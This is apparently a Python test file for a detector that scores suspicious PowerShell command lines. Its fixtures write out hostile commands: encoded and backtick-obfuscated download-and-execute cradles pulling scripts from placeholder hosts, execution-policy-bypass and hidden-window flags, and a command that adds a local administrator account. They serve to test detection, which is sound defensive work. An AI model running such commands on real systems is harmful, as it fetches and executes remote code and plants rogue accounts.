import base64

from app.detection import powershell as ps


def enc(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


def test_decode_roundtrip():
    assert ps.decode_encoded_command(enc("Get-Date")) == "Get-Date"


def test_families_count_once():
    f = ps.analyze("powershell -w hidden -windowstyle hidden -ep bypass -executionpolicy bypass")
    assert sorted(f.families) == ["hidden_window", "policy_bypass"] and f.score == 20


def test_abbreviated_encoded_flags():
    for flag in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "/enc"):
        f = ps.analyze(f"powershell {flag} {enc('IEX (New-Object Net.WebClient).DownloadString(1)')}")
        assert "encoded" in f.families and "download_cradle" in f.families, flag


def test_account_manipulation_in_decoded_payload():
    f = ps.analyze("powershell -enc " + enc("net user evil P@ss1! /add; net localgroup administrators evil /add"))
    assert "account_manipulation" in f.families
    assert "T1136.001" in f.techniques
    assert ps.severity_for(f.score) == "high"


def test_executionpolicy_is_not_encodedcommand():
    assert "encoded" not in ps.analyze("powershell -ExecutionPolicy Bypass -File x.ps1").families


CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://10.30.0.5/a.ps1')"


def test_quoted_encoded_payload_is_decoded():
    for quote in ('"', "'"):
        f = ps.analyze(f"powershell -enc {quote}{enc(CRADLE)}{quote}")
        assert {"encoded", "download_cradle", "invoke_expression"} <= set(f.families), quote
        assert ps.severity_for(f.score) == "critical"


def test_backtick_escapes_are_ignored():
    f = ps.analyze("powershell -c \"I`E`X (N`ew-Ob`ject Net.We`bClient).Downlo`adString('http://10.30.0.5/a.ps1')\"")
    assert {"download_cradle", "invoke_expression"} <= set(f.families)


def test_backticks_inside_encoded_payload():
    f = ps.analyze("powershell -enc " + enc("I`E`X (New-Object Net.WebClient).DownloadString('http://x/a')"))
    assert "invoke_expression" in f.families
